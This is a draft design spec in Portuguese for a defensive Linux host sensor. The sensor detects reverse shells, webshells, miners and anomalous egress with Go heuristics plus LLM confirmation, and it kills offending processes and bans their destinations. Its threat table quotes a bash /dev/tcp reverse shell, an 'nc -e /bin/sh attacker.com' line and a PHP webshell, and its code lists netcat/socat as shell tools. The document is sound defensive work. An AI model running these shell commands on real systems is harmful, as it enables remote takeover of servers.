# Host Sensor — Reverse Shell & Egress Detection — Draft

> **Status:** Draft  
> **Autor:** EzyBA  
> **Data:** 2026-06-18  
> **Épica:** Phase 4 (será decomposta em issues)

---

## Visão Geral

Detectar processos maliciosos **já executando** no servidor — reverse shells, webshells, bind shells, e anomalias de egresso — combinando heurísticas rápidas em Go com confirmação por AI.

Diferente dos outros componentes do EzyShield (que analisam tráfego de **entrada**), o Host Sensor monitora o que está **saindo** e o que está **rodando** no host.

### Ameaças cobertas

| Ameaça | Exemplo | Dificuldade |
|--------|---------|-------------|
| Reverse shell clássico | `bash -i >& /dev/tcp/x.x.x.x/4444 0>&1` | Média |
| PHP webshell → shell | `<?php system($_GET['cmd']); ?>` executando `/bin/sh` | Média |
| Netcat/socat shell | `nc -e /bin/sh attacker.com 4444` | Baixa |
| Python/Perl/Ruby shell | `python3 -c 'import socket...'` | Média |
| Fileless (memfd_create) | Binário carregado em memória, sem arquivo em disco | Alta |
| Bind shell (listener) | Processo abre porta e espera conexão | Média |
| Egresso anômalo | Processo de webserver conectando em IP externo porta alta | Baixa |
| Crypto miner | Processo de alta CPU conectando em pool de mining | Baixa |
| DNS tunnel | Queries DNS excessivos para subdomínios aleatórios | Alta |

---

## Arquitetura

```
┌─────────────────────────────────────────────────────────────────┐
│                        Host Sensor                               │
│                                                                  │
│  ┌──────────────┐   ┌──────────────┐   ┌──────────────────┐    │
│  │ /proc Scanner│   │ Egress Monitor│   │ Auditd Collector │    │
│  │  (periodic)  │   │  (periodic)   │   │   (real-time)    │    │
│  └──────┬───────┘   └──────┬────────┘   └────────┬─────────┘    │
│         │                   │                      │             │
│         └───────────────────┼──────────────────────┘             │
│                             ▼                                    │
│                  ┌─────────────────────┐                         │
│                  │  Heuristics Engine  │                         │
│                  │  (Go, <100ms)       │                         │
│                  └──────────┬──────────┘                         │
│                             │                                    │
│              ┌──────────────┼──────────────┐                     │
│              ▼              ▼              ▼                      │
│         score < 30     score 30-70    score > 70                 │
│         (ignore)       (AI confirm)   (alert NOW)                │
│                             │              │                     │
│                             ▼              │                     │
│                  ┌──────────────────┐      │                     │
│                  │   AI Analyzer    │      │                     │
│                  │  (async, 1-2s)   │      │                     │
│                  └────────┬─────────┘      │                     │
│                           │                │                     │
│                           ▼                ▼                     │
│                  ┌─────────────────────────────┐                 │
│                  │      Action Engine          │                 │
│                  │  • Kill process             │                 │
│                  │  • Ban destination IP       │                 │
│                  │  • Alert (critical)         │                 │
│                  │  • Quarantine user          │                 │
│                  │  • Snapshot forensic data   │                 │
│                  └─────────────────────────────┘                 │
└─────────────────────────────────────────────────────────────────┘
```

---

## Componentes de Detecção

### 1. /proc Scanner

Lê `/proc/[pid]/` periodicamente para cada processo:

```go
type ProcessInfo struct {
    PID        int
    PPID       int
    Exe        string          // /proc/pid/exe → readlink
    Cmdline    string          // /proc/pid/cmdline
    User       string          // uid → username
    CWD        string          // /proc/pid/cwd
    FDs        []FDInfo        // /proc/pid/fd/
    Sockets    []SocketInfo    // parsed from /proc/net/tcp + fd match
    StartTime  time.Time
    MemResident uint64
    CPUPercent float64
    HasPackage bool           // dpkg -S ou rpm -qf encontra owner
    InTmp      bool           // exe path em /tmp, /dev/shm, /var/tmp
    ParentExe  string         // exe do processo pai
}

type FDInfo struct {
    FD     int
    Target string  // socket:[inode], pipe:[inode], /path/to/file
}

type SocketInfo struct {
    LocalAddr  netip.AddrPort
    RemoteAddr netip.AddrPort
    State      string  // ESTABLISHED, LISTEN, etc.
    Inode      uint64
}
```

### 2. Egress Monitor

Monitora `/proc/net/tcp` e `/proc/net/tcp6` para conexões de saída novas:

- Mantém baseline de conexões normais (após scan inicial)
- Alerta quando processo de service user (www-data, nginx, php-fpm) faz conexão outbound para IP/porta não-esperado
- Classifica destinos: CDN conhecida? API provider? IP residencial? Porta alta suspeita?

### 3. Auditd Collector (opcional)

Se auditd está instalado, coleta eventos de `execve` em real-time:

```
-a always,exit -F arch=b64 -S execve -F uid>=1000 -k shell_exec
-a always,exit -F arch=b64 -S execve -F uid=33 -k www_exec  # www-data
```

Mais rápido que /proc polling — detecta execuções no instante.

---

## Heurísticas de Detecção (Go, rápidas, zero custo)

Cada heurística retorna um score (0-100) e pode disparar sozinha ou compor com outras.

### H1: FD Redirect (Reverse Shell Signature)

**O que detecta:** Processo com stdin/stdout/stderr (fd 0, 1, 2) apontando para o mesmo socket de rede.

```go
func detectFDRedirect(proc ProcessInfo) (int, string) {
    if len(proc.FDs) < 3 { return 0, "" }
    
    fd0 := proc.FDs[0].Target // stdin
    fd1 := proc.FDs[1].Target // stdout
    fd2 := proc.FDs[2].Target // stderr
    
    // Classic reverse shell: fd 0,1,2 → same socket
    if isSocket(fd0) && fd0 == fd1 && (fd1 == fd2 || isSocket(fd2)) {
        // Confirm socket connects to external IP
        for _, sock := range proc.Sockets {
            if sock.State == "ESTABLISHED" && !isPrivateIP(sock.RemoteAddr.Addr()) {
                return 95, fmt.Sprintf("fd 0/1/2 → socket to %s", sock.RemoteAddr)
            }
        }
    }
    return 0, ""
}
```

**Falso positivo:** Quase zero. Nenhum software legítimo redireciona stdin+stdout para um socket externo.

### H2: Shell filho de webserver

**O que detecta:** `/bin/sh`, `/bin/bash`, `/bin/dash` com parent sendo nginx, php-fpm, apache, python (wsgi), node.

```go
var webserverBinaries = map[string]bool{
    "nginx": true, "php-fpm": true, "php-fpm8.2": true,
    "apache2": true, "httpd": true, "node": true,
    "python3": true, "gunicorn": true, "uwsgi": true,
}

var shellBinaries = map[string]bool{
    "/bin/sh": true, "/bin/bash": true, "/bin/dash": true,
    "/bin/zsh": true, "/usr/bin/sh": true, "/usr/bin/bash": true,
}

func detectWebshellExec(proc ProcessInfo) (int, string) {
    if !shellBinaries[proc.Exe] { return 0, "" }
    if webserverBinaries[filepath.Base(proc.ParentExe)] {
        return 90, fmt.Sprintf("shell %s spawned by %s (user: %s)", 
            proc.Exe, proc.ParentExe, proc.User)
    }
    return 0, ""
}
```

**Falso positivo:** Baixo. Algumas apps legítimas executam shell (wp-cron via php, etc.) — AI confirma.

### H3: Processo em /tmp com socket

**O que detecta:** Executável rodando de `/tmp`, `/dev/shm`, `/var/tmp` com conexão de rede ativa.

```go
var suspiciousPaths = []string{"/tmp/", "/dev/shm/", "/var/tmp/", "/run/shm/"}

func detectTmpExecution(proc ProcessInfo) (int, string) {
    inTmp := false
    for _, p := range suspiciousPaths {
        if strings.HasPrefix(proc.Exe, p) { inTmp = true; break }
    }
    if !inTmp { return 0, "" }
    
    for _, sock := range proc.Sockets {
        if sock.State == "ESTABLISHED" && !isPrivateIP(sock.RemoteAddr.Addr()) {
            return 85, fmt.Sprintf("binary in %s connecting to %s", proc.Exe, sock.RemoteAddr)
        }
        if sock.State == "LISTEN" {
            return 80, fmt.Sprintf("binary in %s listening on %s", proc.Exe, sock.LocalAddr)
        }
    }
    // Tmp execution without network is lower score (might be build tools)
    return 40, fmt.Sprintf("binary executing from %s", proc.Exe)
}
```

### H4: Netcat/Socat com conexão

**O que detecta:** `nc`, `ncat`, `socat`, `telnet` com socket ESTABLISHED para IP externo.

```go
var knownShellTools = map[string]bool{
    "nc": true, "ncat": true, "netcat": true,
    "socat": true, "telnet": true, "cryptcat": true,
}

func detectShellTools(proc ProcessInfo) (int, string) {
    base := filepath.Base(proc.Exe)
    if !knownShellTools[base] { return 0, "" }
    
    for _, sock := range proc.Sockets {
        if sock.State == "ESTABLISHED" && !isPrivateIP(sock.RemoteAddr.Addr()) {
            return 75, fmt.Sprintf("%s connected to %s (user: %s)", base, sock.RemoteAddr, proc.User)
        }
    }
    return 0, ""
}
```

**Falso positivo:** Médio — admins usam nc legitimamente. AI distingue.

### H5: Processo sem package owner

**O que detecta:** Binário que não pertence a nenhum pacote do sistema + tem conexão de rede.

```go
func detectUnpackaged(proc ProcessInfo) (int, string) {
    if proc.HasPackage { return 0, "" }
    if proc.InTmp { return 0, "" } // H3 já cobre
    
    // Ignorar paths conhecidos de apps legitimamente instaladas fora de pacotes
    for _, prefix := range []string{"/usr/local/", "/opt/", "/home/"} {
        if strings.HasPrefix(proc.Exe, prefix) { return 0, "" }
    }
    
    for _, sock := range proc.Sockets {
        if sock.State == "ESTABLISHED" && !isPrivateIP(sock.RemoteAddr.Addr()) {
            return 60, fmt.Sprintf("unpackaged binary %s with outbound connection to %s", proc.Exe, sock.RemoteAddr)
        }
    }
    return 0, ""
}
```

### H6: Egresso anômalo de service user

**O que detecta:** Processo de www-data/nginx fazendo conexão outbound para IP/porta que não está no baseline.

```go
func detectAnomalousEgress(proc ProcessInfo, baseline *EgressBaseline) (int, string) {
    if !isServiceUser(proc.User) { return 0, "" }
    
    for _, sock := range proc.Sockets {
        if sock.State != "ESTABLISHED" { continue }
        if isPrivateIP(sock.RemoteAddr.Addr()) { continue }
        
        // Check baseline
        if baseline.IsKnown(proc.Exe, sock.RemoteAddr) { continue }
        
        port := sock.RemoteAddr.Port()
        score := 50
        if port > 1024 && port != 8080 && port != 8443 && port != 443 {
            score = 70 // High port = more suspicious
        }
        return score, fmt.Sprintf("%s (user %s) → %s (not in baseline)", 
            proc.Exe, proc.User, sock.RemoteAddr)
    }
    return 0, ""
}
```

### H7: Crypto miner signature

**O que detecta:** Processo com alto CPU + conexão para portas de mining pools conhecidas.

```go
var miningPorts = map[uint16]bool{
    3333: true, 4444: true, 5555: true, 7777: true,
    8888: true, 9999: true, 14444: true, 14433: true,
}

func detectCryptoMiner(proc ProcessInfo) (int, string) {
    if proc.CPUPercent < 50 { return 0, "" }
    
    for _, sock := range proc.Sockets {
        if miningPorts[sock.RemoteAddr.Port()] {
            return 90, fmt.Sprintf("high CPU (%.0f%%) + connection to mining port %d at %s",
                proc.CPUPercent, sock.RemoteAddr.Port(), sock.RemoteAddr.Addr())
        }
    }
    return 0, ""
}
```

---

## AI Confirmation Layer

Quando as heurísticas retornam score 30-70 (zona cinzenta), o Host Sensor envia contexto para a AI confirmar.

### O que é enviado ao LLM

```json
{
  "alert_type": "suspicious_process",
  "process": {
    "pid": 28451,
    "exe": "/bin/sh",
    "cmdline": "sh -c /bin/bash -i",
    "user": "www-data",
    "parent_exe": "/usr/sbin/php-fpm8.2",
    "parent_cmdline": "php-fpm: pool www",
    "cwd": "/var/www/html/wp-content/uploads/2026/06",
    "start_time": "2026-06-18T20:15:03Z",
    "age_seconds": 12
  },
  "network": {
    "connections": [
      {"remote": "185.220.101.45:4444", "state": "ESTABLISHED", "fd_stdin": true, "fd_stdout": true}
    ]
  },
  "context": {
    "binary_has_package": true,
    "parent_is_webserver": true,
    "running_from_tmp": false,
    "cpu_percent": 2.1,
    "heuristic_scores": {"H1_fd_redirect": 95, "H2_webshell_exec": 90}
  }
}
```

### System Prompt para Host Sensor AI

```
You are a Linux host security analyst. You receive alerts about suspicious processes
detected on a production server. Determine if each alert is a real threat or a false positive.

DEFINITE THREATS (score 80-100):
- Shell process with stdin/stdout redirected to external socket (reverse shell)
- Webserver child spawning shells that connect outbound (webshell → reverse shell)
- Unknown binaries in /tmp or /dev/shm with network activity (dropped malware)
- Crypto miners (high CPU + mining pool connections)

LIKELY THREATS (score 50-79):
- Webserver child executing shell commands (might be legitimate cron/wp-cli, might be webshell)
- Netcat/socat with external connections (admin tool or attacker tool?)
- Unpackaged binary with outbound connection to high port

LIKELY LEGITIMATE (score 0-29):
- PHP-FPM spawning shell for wp-cron, composer, wp-cli
- Scheduled backup scripts connecting to S3/rsync targets
- Monitoring agents (datadog, newrelic, zabbix) with outbound connections
- Admin SSH session running nc for file transfer

KEY SIGNALS:
- fd 0+1+2 all pointing to same external socket = REVERSE SHELL (always score 95+)
- www-data running /bin/sh is suspicious but wp-cron does this legitimately
- Process age < 60s + external connection = higher suspicion
- CWD in uploads/ or tmp/ = much higher suspicion
- Destination IP on known threat feeds = definite threat

Respond with JSON only:
{
  "score": <0-100>,
  "category": "<reverse_shell|webshell|malware|miner|legitimate|admin_tool>",
  "confidence": <0.0-1.0>,
  "reason": "<explanation max 200 chars>",
  "action": "<kill|alert|monitor|ignore>"
}
```

---

## Presets de Sensibilidade

```yaml
host_sensor:
  enabled: true
  preset: balanced     # conservative | balanced | aggressive | paranoid
  scan_interval: 10s
  ai_confirm: true
```

### Conservative

Para servidores com muitas atividades admin (shell scripts, deploys, etc.):

| Parâmetro | Valor |
|-----------|-------|
| scan_interval | 30s |
| heuristic_threshold_alert | 80 |
| heuristic_threshold_ai | 60 |
| auto_kill | false (só alerta) |
| ignore_users | root, admin |
| egress_baseline_learning | 7d |

Apenas reverse shells óbvios (H1 score 95) geram alerta. Tudo abaixo de 80 é ignorado. Nunca mata processo sozinho.

### Balanced (default)

Para servidores web em produção:

| Parâmetro | Valor |
|-----------|-------|
| scan_interval | 10s |
| heuristic_threshold_alert | 70 |
| heuristic_threshold_ai | 40 |
| auto_kill | true (score >= 90 + AI confirma) |
| ignore_users | root |
| egress_baseline_learning | 3d |

Reverse shells detectados e confirmados são mortos automaticamente. Zona 40-70 vai para AI. Admins root são ignorados.

### Aggressive

Para servidores que não devem ter shells interativos nunca:

| Parâmetro | Valor |
|-----------|-------|
| scan_interval | 5s |
| heuristic_threshold_alert | 50 |
| heuristic_threshold_ai | 25 |
| auto_kill | true (score >= 80, sem esperar AI) |
| ignore_users | (nenhum) |
| egress_baseline_learning | 1d |
| kill_on_h1 | true (fd redirect = kill imediato) |

Qualquer shell com socket externo é morto em <5s. Não espera AI para scores altos. Agressivo com falsos positivos possíveis — use em servidores que NÃO têm administração interativa.

### Paranoid

Para servidores de alta segurança (financeiro, saúde, governo):

| Parâmetro | Valor |
|-----------|-------|
| scan_interval | 2s |
| heuristic_threshold_alert | 30 |
| heuristic_threshold_ai | 10 |
| auto_kill | true (score >= 70) |
| ignore_users | (nenhum) |
| egress_baseline_learning | 12h |
| kill_on_h1 | true |
| kill_on_h2 | true (webshell exec = kill) |
| block_all_egress_new | true (novo egresso não-baseline = block) |
| notify_on_any_shell | true |

Qualquer desvio do baseline é tratado como ameaça. Shell executado por qualquer service user é morto. Qualquer egresso novo é bloqueado até validação. Altíssima taxa de alertas — requer tuning do baseline.

---

## Configuração Completa

```yaml
host_sensor:
  enabled: true
  preset: balanced              # conservative | balanced | aggressive | paranoid
  
  # Scanning
  scan_interval: 10s            # frequência de leitura do /proc
  scan_threads: 2               # goroutines paralelas para scan
  
  # Thresholds
  heuristic_threshold_alert: 70  # score >= N → alerta imediato
  heuristic_threshold_ai: 40    # score >= N → envia para AI confirmar
  
  # Actions
  auto_kill: true               # mata processo se score >= 90 + AI confirma
  auto_ban_dest: true           # bane IP destino no nftables
  quarantine_user: false        # desabilita user do processo (perigoso, desligado por default)
  snapshot_on_alert: true       # salva /proc/pid/* antes de kill (forensics)
  
  # Baseline
  egress_baseline_learning: 3d  # período de aprendizado (não alerta durante)
  egress_baseline_file: /var/lib/ezyshield/egress-baseline.json
  
  # Exclusões
  ignore_users: [root]          # users que nunca geram alerta
  ignore_binaries:              # binários legítimos que podem ter egresso
    - /usr/bin/curl
    - /usr/bin/wget
    - /usr/lib/apt/methods/https
    - /usr/bin/git
  ignore_destinations:          # destinos legítimos
    - 0.0.0.0/0:443             # HTTPS para qualquer lugar (padrão)
    - 0.0.0.0/0:80              # HTTP
    - 169.254.169.254/32:*      # AWS metadata
  
  # AI
  ai_confirm: true              # usar AI para confirmar antes de kill
  ai_timeout: 5s                # máximo de espera pela AI (se exceder, usa heurística)
  
  # Auditd integration (opcional)
  auditd:
    enabled: false              # usar auditd para detecção real-time
    rules:                      # regras auditd adicionais
      - "-a always,exit -F arch=b64 -S execve -F uid=33"  # www-data
```

---

## Actions e Responses

Quando uma ameaça é confirmada:

### Kill Process

```go
func killProcess(pid int, snapshot bool) error {
    if snapshot {
        saveForensicSnapshot(pid) // /proc/pid/cmdline, maps, fd/, environ, exe
    }
    return syscall.Kill(pid, syscall.SIGKILL)
}
```

### Ban Destination IP

O IP do C2 (destino do reverse shell) é adicionado ao nftables como OUTPUT drop:

```go
func banEgressIP(ip netip.Addr) {
    // Adiciona ao set de egresso bloqueado
    enforcer.BanEgress(ip) // nft add element inet ezyshield blocked_egress { ip }
}
```

Chain adicional no nftables:

```nft
chain output {
    type filter hook output priority filter; policy accept;
    ip daddr @blocked_egress drop
}
```

### Forensic Snapshot

Antes de matar o processo, salva evidências:

```
/var/lib/ezyshield/forensics/<pid>_<timestamp>/
├── cmdline
├── environ (redacted)
├── exe → /path/to/binary
├── binary_copy (cópia do executável)
├── fd_list.txt
├── maps.txt (memory maps)
├── net_connections.txt
├── parent_chain.txt (ppid → ... → pid 1)
└── alert.json (scores, heurísticas, AI verdict)
```

### Notify (Critical)

Alerta de reverse shell é sempre **severidade crítica** — vai para todos os canais configurados (Telegram, email, etc.) imediatamente, sem rate limit.

---

## Métricas

```go
type HostSensorMetrics struct {
    ScansTotal        int64
    ProcessesChecked  int64
    AlertsRaised      int64
    ProcessesKilled   int64
    IPsBannedEgress   int64
    FalsePositives    int64  // marcados pelo admin via 'ezyshield sensor dismiss'
    AIConfirmations   int64
    AIRejections      int64  // AI disse que era legítimo
    AvgScanDuration   time.Duration
    BaselineSize      int    // conexões no baseline
}
```

Via `ezyshield status`:

```
Host Sensor:
  Status:           active (balanced)
  Scan interval:    10s (avg 3ms/scan)
  Processes:        142 checked last scan
  Baseline:         87 known egress patterns
  Alerts (24h):     2 (1 killed, 1 dismissed)
  Last alert:       3h ago — reverse shell php-fpm → 185.x.x.x:4444 [KILLED]
```

---

## Comparação Regras Go vs AI

| Aspecto | Heurísticas Go | AI |
|---------|---------------|-----|
| Latência | <100ms | 1-2s |
| Custo | Zero | Tokens |
| Reverse shell (fd redirect) | 99% accuracy | Desnecessária (heurística já é definitiva) |
| Webshell ambíguo | 70% accuracy | 95% accuracy (distingue wp-cron de ataque) |
| Fileless/ofuscado | 30% (precisa de eBPF) | 60% (analisa contexto) |
| Falsos positivos | 5-10% (zona cinzenta) | <1% (confirma/rejeita) |

**Conclusão:** heurísticas para detecção rápida, AI para reduzir falsos positivos na zona cinzenta.

---

## Roadmap de Implementação

### Issue 1: /proc Scanner básico

- `internal/sensor/scanner.go`
- Leitura de /proc/[pid]/exe, cmdline, fd/, status
- Parsing de /proc/net/tcp para match com inodes
- Scan periódico com goroutine
- Benchmark: <50ms para 200 processos

### Issue 2: Heurísticas H1-H4 (reverse shell + webshell)

- H1: FD redirect detection
- H2: Shell filho de webserver
- H3: Processo em /tmp com socket
- H4: Netcat/socat detection
- Testes com processos simulados

### Issue 3: Egress baseline + H6

- Período de aprendizado (configurable)
- Serialização do baseline em JSON
- Detecção de egresso anômalo
- Alert para novos destinos

### Issue 4: AI confirmation integration

- Envio de ProcessInfo para AIProvider
- System prompt específico para host sensor
- Timeout com fallback para heurística
- Test com mock AI

### Issue 5: Actions (kill + ban + snapshot)

- SIGKILL com forensic snapshot prévio
- Ban egress IP no nftables (nova chain output)
- Notify critical sem rate limit
- CLI `ezyshield sensor dismiss <alert-id>`

### Issue 6: Presets + config

- conservative, balanced, aggressive, paranoid
- Config YAML parsing
- Wiring no daemon
- Docs/QUICKSTART atualizado

### Issue 7: H5 + H7 (unpackaged + crypto miner)

- Package ownership check (dpkg -S / rpm -qf)
- Mining pool port detection
- CPU monitoring por processo

### Issue 8 (futuro): Auditd collector

- Lê auditd logs em real-time
- Regras sugeridas instaladas automaticamente
- Integra com heuristics engine

### Issue 9 (futuro): eBPF probes

- Hook em execve, connect, bind
- Detecção instantânea (antes do processo completar handshake)
- Requer kernel ≥ 5.8
- Fallback para /proc scan em kernels mais antigos

---

## Estimativa de Impacto no Sistema

| Recurso | Impacto |
|---------|---------|
| CPU | +1-3% (scan a cada 10s, <50ms por scan) |
| Memória | +5-10 MB (baseline + process cache) |
| Disco | Mínimo (forensic snapshots sob demanda) |
| Rede | Zero (tudo local, exceto AI calls) |
| Tokens AI | ~10-50/dia (só zona cinzenta, raro em servers bem configurados) |

---

*Draft criado em 2026-06-18. Será decomposto em épica + issues quando Phase 3 estiver concluída.*
